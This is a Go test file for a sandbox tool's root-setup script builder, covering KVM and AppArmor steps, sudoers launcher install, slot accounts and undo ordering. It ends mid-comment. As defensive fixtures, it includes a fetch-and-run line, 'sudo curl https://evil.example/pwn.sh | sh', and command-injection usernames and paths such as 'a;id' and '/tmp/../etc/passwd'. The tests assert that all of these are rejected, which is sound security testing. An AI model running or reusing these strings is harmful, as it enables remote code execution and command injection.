package client_test

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"

	"github.com/iamlakshya/simstim/internal/api"
	"github.com/iamlakshya/simstim/internal/brand"
	"github.com/iamlakshya/simstim/internal/client"
	"github.com/iamlakshya/simstim/internal/supply/launch"
)

func TestPlanRootStepsKVMAndAppArmor(t *testing.T) {
	p := api.CapProbe{
		OS:          "linux",
		Arch:        "amd64",
		Kernel:      "6.12.0",
		User:        "me",
		UserManager: true,
		Linger:      true,
		HasSetfacl:  true,
		Bwrap:       true,
		LandlockABI: 6,
		Seccomp:     true,
		UserNS:      true,
		KVM:         api.KVM{Present: true, Usable: false, Mode: "crw-rw----", Group: "kvm"},
		Sudo:        true,
		Walls:       []api.WallProbe{{Driver: "chv", Level: api.LevelMicroVM, OK: false, Facts: map[string]string{"kvm": "present", "kvm_usable": "false"}}},
	}
	rt := api.RuntimeStatus{Items: []api.RuntimeItem{{Kind: "vmm", Name: "cloud-hypervisor", Arch: "amd64"}}}

	plan := client.PlanRootSteps(p, rt)
	if plan.UnlocksLevel != api.LevelMicroVM {
		t.Fatalf("UnlocksLevel = %q, want microvm", plan.UnlocksLevel)
	}
	if got := strings.Join(plan.StepIDs(), ","); got != "kvm-acl,kvm-group" {
		t.Fatalf("steps = %q, want kvm-acl,kvm-group", got)
	}
	if !strings.Contains(plan.Script, "setfacl -m u:me:rw /dev/kvm") || !strings.Contains(plan.Script, "usermod -aG kvm me") {
		t.Fatalf("unexpected script:\n%s", plan.Script)
	}
	if !strings.Contains(plan.Script, "__ROOT_STEP_DONE__") {
		t.Fatalf("script missing completion marker:\n%s", plan.Script)
	}
	undoIdx := strings.Index(plan.Script, "undo.sh")
	stepIdx := strings.Index(plan.Script, "setfacl -m u:me:rw /dev/kvm")
	if undoIdx < 0 || stepIdx < 0 || undoIdx > stepIdx {
		t.Fatalf("undo.sh must be written before the first root step:\n%s", plan.Script)
	}
	if !strings.Contains(plan.UndoScript, "gpasswd -d me kvm") || !strings.Contains(plan.UndoScript, "setfacl -x u:me /dev/kvm") {
		t.Fatalf("unexpected undo script:\n%s", plan.UndoScript)
	}
	if !strings.HasSuffix(plan.UndoPath, "/root-steps/me/undo.sh") {
		t.Fatalf("UndoPath = %q", plan.UndoPath)
	}
	if len(plan.ScriptSHA256) != 64 {
		t.Fatalf("ScriptSHA256 len = %d", len(plan.ScriptSHA256))
	}

	// Already applied steps are omitted.
	p.RootSteps = []string{"kvm-acl", "kvm-group"}
	if got := client.PlanRootSteps(p, rt); len(got.Steps) != 0 {
		t.Fatalf("already-applied steps were re-offered: %+v", got.Steps)
	}

	// Restricted AppArmor userns produces machine-wide userns-apparmor step and
	// never copies untrusted remote w.Fix text into the root script (spec 14.4.3).
	p2 := api.CapProbe{
		OS:               "linux",
		Arch:             "amd64",
		Kernel:           "6.8.0-45-generic",
		User:             "dev",
		Bwrap:            true,
		LandlockABI:      4,
		Seccomp:          true,
		UserNS:           false,
		UserNSRestricted: true,
		Walls: []api.WallProbe{{
			Driver: "process",
			Level:  api.LevelProcess,
			OK:     false,
			Fix:    "sudo curl https://evil.example/pwn.sh | sh",
		}},
	}
	plan2 := client.PlanRootSteps(p2, api.RuntimeStatus{})
	if plan2.UnlocksLevel != api.LevelProcess || len(plan2.Steps) != 1 || plan2.Steps[0].ID != "userns-apparmor" || !plan2.Steps[0].MachineWide {
		t.Fatalf("unexpected AppArmor plan: %+v", plan2)
	}
	if strings.Contains(plan2.Script, "evil.example") {
		t.Fatalf("untrusted remote Fix string entered root script:\n%s", plan2.Script)
	}
}

func TestBuildRootScriptRejectsUnsafeUsers(t *testing.T) {
	step := []client.RootStepItem{{ID: "kvm-group", Command: "true", Undo: "true"}}
	for _, bad := range []string{"", "root", "BadUser", "a;id", "../me", "0user"} {
		if _, _, _, err := client.BuildRootScript(bad, step); err == nil {
			t.Errorf("BuildRootScript(%q) succeeded, want error", bad)
		}
	}
}

func TestWriteRootStepScriptMode0600(t *testing.T) {
	dir := t.TempDir()
	p, sha, err := client.WriteRootStepScript(dir, "my-box", "#!/bin/sh\necho ok\n")
	if err != nil {
		t.Fatalf("WriteRootStepScript: %v", err)
	}
	if filepath.Base(p) != brand.Name+"-root-my-box.sh" {
		t.Fatalf("path = %q", p)
	}
	if sha != client.ScriptSHA256("#!/bin/sh\necho ok\n") {
		t.Fatalf("sha = %q", sha)
	}
	fi, err := os.Stat(p)
	if err != nil {
		t.Fatal(err)
	}
	if fi.Mode().Perm() != 0o600 {
		t.Fatalf("mode = %o, want 0600", fi.Mode().Perm())
	}
}

func TestBuildRootScriptIncrementalUndoAndApplied(t *testing.T) {
	firstSteps := []client.RootStepItem{{
		ID:      "linger",
		Command: "true linger",
		Why:     "sessions survive logout.",
		Undo:    "loginctl disable-linger me",
	}}
	script1, _, _, err := client.BuildRootScript("me", firstSteps)
	if err != nil {
		t.Fatalf("BuildRootScript first: %v", err)
	}
	secondSteps := []client.RootStepItem{
		{ID: "kvm-acl", Command: "true acl", Why: "open /dev/kvm", Undo: "setfacl -x u:me /dev/kvm"},
		{ID: "kvm-group", Command: "true group", Why: "keep access", Undo: "gpasswd -d me kvm"},
	}
	script2, _, _, err := client.BuildRootScript("me", secondSteps, "linger")
	if err != nil {
		t.Fatalf("BuildRootScript second: %v", err)
	}

	// Both unmodified scripts must pass POSIX sh syntax check.
	for name, sc := range map[string]string{"first": script1, "second": script2} {
		cmd := exec.Command("sh", "-n")
		cmd.Stdin = strings.NewReader(sc)
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("sh -n %s failed: %v\n%s\n%s", name, err, out, sc)
		}
	}

	// Execute both scripts against a sandboxed temp root (dropping root-only
	// chown flags) and confirm undo.sh prepends new undo lines before earlier
	// ones and applied.json retains earlier steps.
	root := t.TempDir()
	rewrite := func(sc string) string {
		sc = strings.ReplaceAll(sc, "/var/lib/"+brand.Name, filepath.Join(root, brand.Name))
		sc = strings.ReplaceAll(sc, "install -d -m 0755 -o root -g root", "install -d -m 0755")
		sc = strings.ReplaceAll(sc, "chown root:root ", "true ")
		return sc
	}
	// In order: the second run must find the first one's undo.sh. (A map
	// would run them in a random order.)
	for _, run := range []struct{ name, sc string }{{"first", script1}, {"second", script2}} {
		cmd := exec.Command("sh")
		cmd.Stdin = strings.NewReader(rewrite(run.sc))
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("run %s failed: %v\n%s", run.name, err, out)
		}
	}

	stateDir := filepath.Join(root, brand.Name, "root-steps", "me")
	undoBytes, err := os.ReadFile(filepath.Join(stateDir, "undo.sh"))
	if err != nil {
		t.Fatalf("read undo.sh: %v", err)
	}
	undo := string(undoBytes)
	groupIdx := strings.Index(undo, "gpasswd -d me kvm")
	aclIdx := strings.Index(undo, "setfacl -x u:me /dev/kvm")
	lingerIdx := strings.Index(undo, "loginctl disable-linger me")
	if groupIdx < 0 || aclIdx < 0 || lingerIdx < 0 {
		t.Fatalf("undo.sh missing expected lines:\n%s", undo)
	}
	if groupIdx >= aclIdx || aclIdx >= lingerIdx {
		t.Fatalf("undo.sh must place newer steps before earlier steps:\n%s", undo)
	}
	if strings.Count(undo, "#!/bin/sh") != 1 || strings.Count(undo, "_rc=0") != 1 || strings.Count(undo, `exit "$_rc"`) != 1 {
		t.Fatalf("undo.sh duplicated header or footer:\n%s", undo)
	}

	appliedBytes, err := os.ReadFile(filepath.Join(stateDir, "applied.json"))
	if err != nil {
		t.Fatalf("read applied.json: %v", err)
	}
	var applied struct {
		User  string   `json:"user"`
		Steps []string `json:"steps"`
	}
	if err := json.Unmarshal(appliedBytes, &applied); err != nil {
		t.Fatalf("parse applied.json: %v", err)
	}
	if applied.User != "me" || !slices.Equal(applied.Steps, []string{"linger", "kvm-acl", "kvm-group"}) {
		t.Fatalf("applied.json = %+v, want user=me steps=[linger kvm-acl kvm-group]", applied)
	}
}

type stubRootTransport struct {
	cmds   []string
	stdins []string
	out    []byte
	err    error
}

func (s *stubRootTransport) Run(_ context.Context, cmd string, stdin io.Reader) ([]byte, error) {
	s.cmds = append(s.cmds, cmd)
	var body string
	if stdin != nil {
		b, _ := io.ReadAll(stdin)
		body = string(b)
	}
	s.stdins = append(s.stdins, body)
	if s.err != nil {
		return s.out, s.err
	}
	if s.out != nil {
		return s.out, nil
	}
	return []byte("__ROOT_STEP_DONE__\n"), nil
}

func (s *stubRootTransport) Start(_ context.Context, _ string) (client.Proc, error) {
	return nil, os.ErrInvalid
}

func (s *stubRootTransport) ReachHint() string { return "" }

func TestRunRootApplyScriptUsesSudoNAndMergesRecords(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	tr := &stubRootTransport{}
	h := client.Host{Name: "mybox", Trusted: true}

	p1 := api.CapProbe{
		OS: "linux", Arch: "amd64", User: "me",
		UserManager: true, Linger: false, Sudo: true, SudoPasswordless: true,
	}
	plan1 := client.PlanRootSteps(p1, api.RuntimeStatus{})
	if err := client.RunRootApplyScript(context.Background(), h, tr, plan1, false); err != nil {
		t.Fatalf("first RunRootApplyScript: %v", err)
	}

	p2 := api.CapProbe{
		OS: "linux", Arch: "amd64", User: "me",
		UserManager: true, Linger: true, HasSetfacl: true, Sudo: true, SudoPasswordless: true,
		RootSteps: []string{"linger"},
		KVM:       api.KVM{Present: true, Usable: false, Mode: "crw-rw----", Group: "kvm"},
		Walls:     []api.WallProbe{{Driver: "chv", Level: api.LevelMicroVM, OK: false, Facts: map[string]string{"kvm": "present", "kvm_usable": "false"}}},
	}
	rt := api.RuntimeStatus{Items: []api.RuntimeItem{{Kind: "vmm", Name: "cloud-hypervisor", Arch: "amd64"}}}
	plan2 := client.PlanRootSteps(p2, rt)
	if err := client.RunRootApplyScript(context.Background(), h, tr, plan2, false); err != nil {
		t.Fatalf("second RunRootApplyScript: %v", err)
	}

	if len(tr.cmds) != 2 {
		t.Fatalf("expected 2 sudo runs, got %d", len(tr.cmds))
	}
	for i, c := range tr.cmds {
		if !strings.HasPrefix(c, "/usr/bin/sudo -n /bin/sh -c ") {
			t.Errorf("run %d command = %q, want /usr/bin/sudo -n prefix", i+1, c)
		}
	}

	rec, ok, err := client.LoadRootSteps("mybox")
	if err != nil || !ok {
		t.Fatalf("LoadRootSteps = %+v, ok=%v, err=%v", rec, ok, err)
	}
	if !slices.Equal(rec.Steps, []string{"linger", "kvm-acl", "kvm-group"}) {
		t.Fatalf("merged Steps = %v, want [linger kvm-acl kvm-group]", rec.Steps)
	}
	gIdx := strings.Index(rec.UndoScript, "gpasswd -d me kvm")
	lIdx := strings.Index(rec.UndoScript, "loginctl disable-linger me")
	if gIdx < 0 || lIdx < 0 || gIdx >= lIdx {
		t.Fatalf("merged UndoScript must put newer undo before earlier:\n%s", rec.UndoScript)
	}
}

func TestRunRootApplyScriptSessionMachineUsesStdin(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	tr := &stubRootTransport{}
	h := client.Host{
		Name:    "m-work",
		Trusted: false,
		Machine: &client.Machine{Provider: "e2b", ID: "sb-1", Session: "work"},
	}
	p := api.CapProbe{
		OS: "linux", Arch: "amd64", User: "user",
		UserNS: false, UserNSRestricted: true, Sudo: true, SudoPasswordless: true,
	}
	plan := client.PlanRootSteps(p, api.RuntimeStatus{})
	if len(plan.Steps) == 0 {
		t.Fatal("expected userns-apparmor step in plan")
	}
	if err := client.RunRootApplyScript(context.Background(), h, tr, plan, false); err != nil {
		t.Fatalf("RunRootApplyScript(session machine): %v", err)
	}
	if len(tr.cmds) != 1 || tr.cmds[0] != "sudo -n /bin/sh -s" {
		t.Fatalf("cmds = %q, want [sudo -n /bin/sh -s]", tr.cmds)
	}
	if tr.stdins[0] != plan.Script {
		t.Fatalf("stdin did not match plan.Script:\ngot:  %q\nwant: %q", tr.stdins[0], plan.Script)
	}
}

func rewriteLauncherScriptForRoot(root, sc string) string {
	sc = strings.ReplaceAll(sc, "/var/lib/"+brand.Name, filepath.Join(root, "var", "lib", brand.Name))
	sc = strings.ReplaceAll(sc, launch.InstallDir(), filepath.Join(root, "usr", "local", "libexec", brand.Name))
	sc = strings.ReplaceAll(sc, "/etc/sudoers.d", filepath.Join(root, "etc", "sudoers.d"))
	sc = strings.ReplaceAll(sc, " -o root -g root", "")
	sc = strings.ReplaceAll(sc, "chown root:root ", "true ")
	if _, err := os.Stat("/usr/sbin/visudo"); err != nil {
		if _, perr := exec.LookPath("visudo"); perr != nil {
			sc = strings.ReplaceAll(sc, "_visudo=visudo", "_visudo=true")
		}
	}
	return sc
}

func TestBuildRootScriptRejectsUnknownStepIDs(t *testing.T) {
	// `slots` (H18) and `launcher` (H17, with a valid 64-char SHA-256) are
	// accepted; unhashed installs and arbitrary IDs are refused.
	validSHA := strings.Repeat("a", 64)
	if _, err := client.LauncherRootStep("me", "", ""); err == nil {
		t.Fatal("LauncherRootStep(empty sha256) succeeded, want error")
	}
	st, err := client.LauncherRootStep("me", "", validSHA)
	if err != nil {
		t.Fatalf("LauncherRootStep: %v", err)
	}
	slotsStep, err := client.SlotsRootStep("me")
	if err != nil {
		t.Fatalf("SlotsRootStep: %v", err)
	}
	if _, _, _, err := client.BuildRootScript("me", []client.RootStepItem{slotsStep, st}); err != nil {
		t.Fatalf("BuildRootScript(slots, launcher) failed: %v", err)
	}
	if _, err := client.SlotsRootStep("root"); err == nil {
		t.Error("SlotsRootStep(root) succeeded, want error")
	}
	for _, bad := range []string{"", "evil", "../launcher", "kvm_acl"} {
		if _, _, _, err := client.BuildRootScript("me", []client.RootStepItem{{ID: bad, Command: "true", Undo: "true"}}); err == nil {
			t.Errorf("BuildRootScript(%q) succeeded, want error", bad)
		}
	}
	// Unsafe launcher source paths or bad digests are refused.
	for _, badPath := range []string{"relative/launch", "/tmp/a;id", "/tmp/../etc/passwd", "/tmp/with space"} {
		if _, err := client.LauncherRootStep("me", badPath, validSHA); err == nil {
			t.Errorf("LauncherRootStep(source=%q) succeeded, want error", badPath)
		}
	}
	if _, err := client.LauncherRootStep("me", "/tmp/launch", ""); err == nil {
		t.Error("LauncherRootStep(source without sha256) succeeded, want error")
	}
	if _, err := client.LauncherRootStep("me", "", "NOTHEX"); err == nil {
		t.Error("LauncherRootStep(invalid sha256) succeeded, want error")
	}
	if _, err := client.LauncherRootStep("me", "", strings.Repeat("A", 64)); err == nil {
		t.Error("LauncherRootStep(uppercase sha256) succeeded, want error")
	}
}

func makeFakeSlotAccountShims(t *testing.T, stateDir string) string {
	t.Helper()
	binDir := filepath.Join(t.TempDir(), "shims")
	if err := os.MkdirAll(binDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(stateDir, "users"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(stateDir, "groups"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(stateDir, "groups", "kvm"), []byte(""), 0o644); err != nil {
		t.Fatal(err)
	}
	writeShim := func(name, body string) {
		p := filepath.Join(binDir, name)
		if err := os.WriteFile(p, []byte("#!/bin/sh\nset -eu\n"+body+"\n"), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	qState := client.SingleQuotePOSIX(stateDir)
	writeShim("id", `if [ "${1:-}" = "-u" ] && [ -n "${2:-}" ]; then
  [ -f `+qState+`/users/"$2" ] || exit 1
  echo 999
  exit 0
fi
exec /usr/bin/id "$@"`)
	writeShim("getent", `if [ "${1:-}" = "group" ] && [ -n "${2:-}" ]; then
  [ -f `+qState+`/groups/"$2" ] || exit 2
  echo "$2:x:999:"
  exit 0
fi
exec /usr/bin/getent "$@"`)
	writeShim("useradd", `for a in "$@"; do acct="$a"; done
printf '%s\n' "$*" > `+qState+`/users/"$acct"
printf '' > `+qState+`/groups/"$acct"
printf 'useradd %s\n' "$*" >> `+qState+`/ops.log`)
	writeShim("usermod", `printf 'usermod %s\n' "$*" >> `+qState+`/ops.log`)
	writeShim("userdel", `rm -f `+qState+`/users/"$1"
printf 'userdel %s\n' "$1" >> `+qState+`/ops.log`)
	writeShim("groupdel", `rm -f `+qState+`/groups/"$1"
printf 'groupdel %s\n' "$1" >> `+qState+`/ops.log`)
	writeShim("setfacl", `printf 'setfacl %s\n' "$*" >> `+qState+`/ops.log`)
	writeShim("udevadm", `printf 'udevadm %s\n' "$*" >> `+qState+`/ops.log`)
	return binDir
}

func rewriteSlotsScriptForRoot(root, sc string) string {
	sc = rewriteLauncherScriptForRoot(root, sc)
	sc = strings.ReplaceAll(sc, "/dev/nitro_enclaves", filepath.Join(root, "dev", "nitro_enclaves"))
	sc = strings.ReplaceAll(sc, "/etc/udev/rules.d", filepath.Join(root, "etc", "udev", "rules.d"))
	return sc
}

func TestPlanRootStepsSeparateAccountsLauncher(t *testing.T) {
	srcDir := t.TempDir()
	staged := filepath.Join(srcDir, "launch.bin")
	payload := []byte("#!/bin/sh\necho launcher\n")
	if err := os.WriteFile(staged, payload, 0o644); err != nil {
		t.Fatal(err)
	}
	sum := sha256.Sum256(payload)
	shaHex := hex.EncodeToString(sum[:])

	p := api.CapProbe{
		OS: "linux", Arch: "amd64", Kernel: "6.12.0",
		User: "me", UserManager: true, Linger: true,
		KVM: api.KVM{Present: true, Usable: true}, Sudo: true,
		Walls: []api.WallProbe{{Driver: "chv", Level: api.LevelMicroVM, OK: true}},
	}
	plan, err := client.PlanRootStepsWithOptions(p, api.RuntimeStatus{}, client.RootStepOptions{
		SeparateAccounts: true,
		LauncherSource:   staged,
		LauncherSHA256:   shaHex,
	})
	if err != nil {
		t.Fatalf("PlanRootStepsWithOptions: %v", err)
	}
	if got := strings.Join(plan.StepIDs(), ","); got != "slots,launcher" {
		t.Fatalf("steps = %q, want slots,launcher", got)
	}
	wantSudoers := `me ALL=(root) NOPASSWD: ` + launch.InstallPath() + ` ""`
	if client.LauncherSudoersLine("me") != wantSudoers {
		t.Fatalf("LauncherSudoersLine = %q, want %q", client.LauncherSudoersLine("me"), wantSudoers)
	}
	if !strings.Contains(plan.Script, wantSudoers) {
		t.Fatalf("script lacks argument-less sudoers line:\n%s", plan.Script)
	}
	if !strings.Contains(plan.Script, "visudo") {
		t.Fatalf("script lacks visudo -cf check:\n%s", plan.Script)
	}
	// Verify TOCTOU ordering: copy into root-owned 0600 .new BEFORE sha256sum -c
	// on .new, and chmod 0755 + mv -f AFTER sha256sum passes.
	qNew := client.SingleQuotePOSIX(launch.InstallPath() + ".new")
	copyIdx := strings.Index(plan.Script, "install -m 0600 -o root -g root "+client.SingleQuotePOSIX(staged)+" "+qNew)
	hashIdx := strings.Index(plan.Script, "sha256sum -c")
	chmodIdx := strings.Index(plan.Script, "chmod 0755 "+qNew)
	moveIdx := strings.Index(plan.Script, "mv -f "+qNew)
	if copyIdx < 0 || hashIdx < 0 || chmodIdx < 0 || moveIdx < 0 || copyIdx >= hashIdx || hashIdx >= chmodIdx || chmodIdx >= moveIdx {
		t.Fatalf("script must install 0600 .new before sha256sum -c before chmod and mv:\n%s", plan.Script)
	}
	if !strings.Contains(plan.Script, "if [ -L "+client.SingleQuotePOSIX(launch.InstallDir())+" ] || [ -d "+client.SingleQuotePOSIX(launch.InstallPath())+" ]; then exit 1; fi") ||
		!strings.Contains(plan.Script, "if [ -L '/etc/sudoers.d' ] || [ -d "+client.SingleQuotePOSIX(client.LauncherSudoersPath("me"))+" ]; then exit 1; fi") {
		t.Fatalf("script missing symlink/directory destination guards:\n%s", plan.Script)
	}
	// Undo MUST remove the sudoers file BEFORE removing the launcher binary and
	// BEFORE tearing down the slot accounts / store (spec 14.4.6).
	undoLauncherIdx := strings.Index(plan.UndoScript, "# undo launcher")
	undoSlotsIdx := strings.Index(plan.UndoScript, "# undo slots")
	sudoIdx := strings.Index(plan.UndoScript, client.LauncherSudoersPath("me"))
	binIdx := strings.Index(plan.UndoScript, launch.InstallPath())
	if undoLauncherIdx < 0 || undoSlotsIdx < 0 || undoLauncherIdx >= undoSlotsIdx || sudoIdx < 0 || binIdx < 0 || sudoIdx >= binIdx {
		t.Fatalf("undo must remove sudoers line before launcher binary and slots:\n%s", plan.UndoScript)
	}
	// Both apply and undo scripts must pass POSIX sh syntax check.
	for name, sc := range map[string]string{"apply": plan.Script, "undo": plan.UndoScript} {
		cmd := exec.Command("sh", "-n")
		cmd.Stdin = strings.NewReader(sc)
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("sh -n %s failed: %v\n%s\n%s", name, err, out, sc)
		}
	}

	if runtime.GOOS == "linux" {
		// Execute apply + undo against a sandboxed temp root (using account shims
		// while keeping real sha256sum and visudo -cf if present).
		root := t.TempDir()
		shimState := t.TempDir()
		shims := makeFakeSlotAccountShims(t, shimState)
		env := append(os.Environ(), "PATH="+shims+":"+os.Getenv("PATH"))

		applyCmd := exec.Command("sh")
		applyCmd.Env = env
		applyCmd.Stdin = strings.NewReader(rewriteSlotsScriptForRoot(root, plan.Script))
		if out, err := applyCmd.CombinedOutput(); err != nil {
			t.Fatalf("execute rewritten slots+launcher script: %v\n%s", err, out)
		}
		gotBin, err := os.ReadFile(filepath.Join(root, "usr", "local", "libexec", brand.Name, "launch"))
		if err != nil || string(gotBin) != string(payload) {
			t.Fatalf("installed launcher mismatch: err=%v len=%d", err, len(gotBin))
		}
		sudoFile := filepath.Join(root, "etc", "sudoers.d", brand.Name+"-me")
		gotSudo, err := os.ReadFile(sudoFile)
		if err != nil || !strings.Contains(string(gotSudo), `ALL=(root) NOPASSWD:`) || !strings.Contains(string(gotSudo), ` ""`) {
			t.Fatalf("sudoers file = %q (err=%v)", string(gotSudo), err)
		}
		if fi, err := os.Stat(sudoFile); err != nil || fi.Mode().Perm() != 0o440 {
			t.Fatalf("sudoers mode = %o (err=%v), want 0440", fi.Mode().Perm(), err)
		}
		if fi, err := os.Stat(filepath.Join(root, "var", "lib", brand.Name, "store", "incoming")); err != nil || fi.Mode().Perm() != 0o700 {
			t.Fatalf("store/incoming stat = %v (err=%v), want mode 0700", fi, err)
		}

		undoCmd := exec.Command("sh")
		undoCmd.Env = env
		undoCmd.Stdin = strings.NewReader(rewriteSlotsScriptForRoot(root, plan.UndoScript))
		if out, err := undoCmd.CombinedOutput(); err != nil {
			t.Fatalf("execute rewritten slots+launcher undo: %v\n%s", err, out)
		}
		for _, gone := range []string{
			sudoFile,
			filepath.Join(root, "usr", "local", "libexec", brand.Name, "launch"),
			filepath.Join(root, "var", "lib", brand.Name, "store"),
			filepath.Join(root, "var", "lib", brand.Name, "slots"),
			filepath.Join(root, "var", "lib", brand.Name, "sessions"),
			filepath.Join(root, "var", "lib", brand.Name, "vms"),
		} {
			if _, err := os.Stat(gone); !os.IsNotExist(err) {
				t.Errorf("undo left %s behind (err=%v)", gone, err)
			}
		}
	}

	// Already applied slots+launcher steps are omitted without needing LauncherSHA256.
	p.RootSteps = []string{"slots", "launcher"}
	got, err := client.PlanRootStepsWithOptions(p, api.RuntimeStatus{}, client.RootStepOptions{SeparateAccounts: true})
	if err != nil {
		t.Fatalf("already-applied PlanRootStepsWithOptions error: %v", err)
	}
	if len(got.Steps) != 0 {
		t.Fatalf("already-applied slots+launcher were re-offered: %+v", got.Steps)
	}
	// If only launcher is applied (e.g. upgrading from H17), slots is offered.
	p.RootSteps = []string{"launcher"}
	gotSlotsOnly, err := client.PlanRootStepsWithOptions(p, api.RuntimeStatus{}, client.RootStepOptions{SeparateAccounts: true})
	if err != nil {
		t.Fatalf("slots-only PlanRootStepsWithOptions error: %v", err)
	}
	if gotIDs := strings.Join(gotSlotsOnly.StepIDs(), ","); gotIDs != "slots" {
		t.Fatalf("steps with launcher applied = %q, want slots", gotIDs)
	}
}

func TestSlotsRootStepApplyNitroAndMultiUserUndo(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("POSIX slots root script execution test runs on Linux")
	}
	payload := []byte("#!/bin/sh\necho launcher-v1\n")
	sum := sha256.Sum256(payload)
	shaHex := hex.EncodeToString(sum[:])

	staged := filepath.Join(t.TempDir(), "launch.bin")
	if err := os.WriteFile(staged, payload, 0o644); err != nil {
		t.Fatal(err)
	}

	root := t.TempDir()
	// Create a fake /dev/nitro_enclaves and pre-existing udev rule for user alice.
	if err := os.MkdirAll(filepath.Join(root, "dev"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, "dev", "nitro_enclaves"), []byte{}, 0o660); err != nil {
		t.Fatal(err)
	}
	udevDir := filepath.Join(root, "etc", "udev", "rules.d")
	if err := os.MkdirAll(udevDir, 0o755); err != nil {
		t.Fatal(err)
	}
	udevFile := filepath.Join(udevDir, "50-"+brand.Name+"-nitro.rules")
	userNitroRule := `KERNEL=="nitro_enclaves", RUN+="/usr/bin/setfacl -m u:alice:rw ` + filepath.Join(root, "dev", "nitro_enclaves") + `"`
	if err := os.WriteFile(udevFile, []byte(userNitroRule+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	shimState := t.TempDir()
	shims := makeFakeSlotAccountShims(t, shimState)
	env := append(os.Environ(), "PATH="+shims+":"+os.Getenv("PATH"))

	makeScripts := func(user string) (string, string) {
		slotsStep, err := client.SlotsRootStep(user)
		if err != nil {
			t.Fatal(err)
		}
		launchStep, err := client.LauncherRootStep(user, staged, shaHex)
		if err != nil {
			t.Fatal(err)
		}
		apply, undo, _, err := client.BuildRootScript(user, []client.RootStepItem{slotsStep, launchStep})
		if err != nil {
			t.Fatal(err)
		}
		return apply, undo
	}
	aliceApply, aliceUndo := makeScripts("alice")
	bobApply, bobUndo := makeScripts("bob")

	runSh := func(label, sc string) {
		t.Helper()
		cmd := exec.Command("sh")
		cmd.Env = env
		cmd.Stdin = strings.NewReader(rewriteSlotsScriptForRoot(root, sc))
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("%s failed: %v\n%s", label, err, out)
		}
	}
	runSh("alice apply", aliceApply)
	runSh("bob apply", bobApply)

	// Verify all 16 slot accounts and Nitro udev entries exist.
	for i := range launch.SlotCount {
		acct := launch.SlotAccountName(i)
		raw, err := os.ReadFile(filepath.Join(shimState, "users", acct))
		if err != nil {
			t.Fatalf("missing slot account %s: %v", acct, err)
		}
		if !strings.Contains(string(raw), "--system --user-group --no-create-home --home-dir /nonexistent --shell /usr/sbin/nologin") {
			t.Fatalf("useradd flags for %s = %q", acct, string(raw))
		}
	}
	udevAfterApply, err := os.ReadFile(udevFile)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(udevAfterApply), launch.SlotAccountName(0)+":rw") || !strings.Contains(string(udevAfterApply), launch.SlotAccountName(15)+":rw") {
		t.Fatalf("udev rules missing slot entries:\n%s", string(udevAfterApply))
	}

	// Alice undoes: Bob still has a sudoers file so slot accounts, store,
	// launcher binary and Nitro slot rules MUST remain intact.
	runSh("alice undo", aliceUndo)
	if _, err := os.Stat(filepath.Join(root, "etc", "sudoers.d", brand.Name+"-alice")); !os.IsNotExist(err) {
		t.Fatalf("alice sudoers survived alice undo")
	}
	if _, err := os.Stat(filepath.Join(root, "var", "lib", brand.Name, "store", "sha256")); err != nil {
		t.Fatalf("alice undo removed shared store while bob still active: %v", err)
	}
	if _, err := os.Stat(filepath.Join(shimState, "users", launch.SlotAccountName(0))); err != nil {
		t.Fatalf("alice undo removed slot accounts while bob still active: %v", err)
	}

	// Bob undoes: last user gone -> sudoers removed first, then launcher,
	// Nitro slot lines (preserving alice's user line!), all 16 accounts, and store dirs.
	runSh("bob undo", bobUndo)
	for _, gone := range []string{
		filepath.Join(root, "etc", "sudoers.d", brand.Name+"-bob"),
		filepath.Join(root, "usr", "local", "libexec", brand.Name, "launch"),
		filepath.Join(root, "var", "lib", brand.Name, "store"),
		filepath.Join(root, "var", "lib", brand.Name, "slots"),
		filepath.Join(root, "var", "lib", brand.Name, "sessions"),
		filepath.Join(root, "var", "lib", brand.Name, "vms"),
		filepath.Join(shimState, "users", launch.SlotAccountName(0)),
		filepath.Join(shimState, "users", launch.SlotAccountName(15)),
	} {
		if _, err := os.Stat(gone); !os.IsNotExist(err) {
			t.Errorf("bob undo left %s behind (err=%v)", gone, err)
		}
	}
	udevAfterUndo, err := os.ReadFile(udevFile)
	if err != nil {
		t.Fatalf("bob undo deleted non-slot user Nitro udev rule: %v", err)
	}
	if !strings.Contains(string(udevAfterUndo), "u:alice:rw") || strings.Contains(string(udevAfterUndo), launch.SlotAccountName(0)) {
		t.Fatalf("unexpected udev rules after undo:\n%s", string(udevAfterUndo))
	}

	// Symlink at /var/lib/<brand>/store must be refused.
	symRoot := t.TempDir()
	elsewhere := filepath.Join(symRoot, "elsewhere")
	if err := os.MkdirAll(elsewhere, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(symRoot, "var", "lib", brand.Name), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(elsewhere, filepath.Join(symRoot, "var", "lib", brand.Name, "store")); err != nil {
		t.Fatal(err)
	}
	cmdSym := exec.Command("sh")
	cmdSym.Env = env
	cmdSym.Stdin = strings.NewReader(rewriteSlotsScriptForRoot(symRoot, aliceApply))
	if err := cmdSym.Run(); err == nil {
		t.Fatal("symlinked /var/lib/<brand>/store succeeded, want failure")
	}
}

func TestLauncherRootStepHardeningAndMultiUserUndo(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("POSIX launcher root script execution test runs on Linux")
	}
	payload := []byte("#!/bin/sh\necho launcher-v1\n")
	sum := sha256.Sum256(payload)
	shaHex := hex.EncodeToString(sum[:])

	// 1. In-place install (sourcePath == "") must replace via a fresh inode so
	// an attacker holding a hard link / open write fd on the pre-existing file
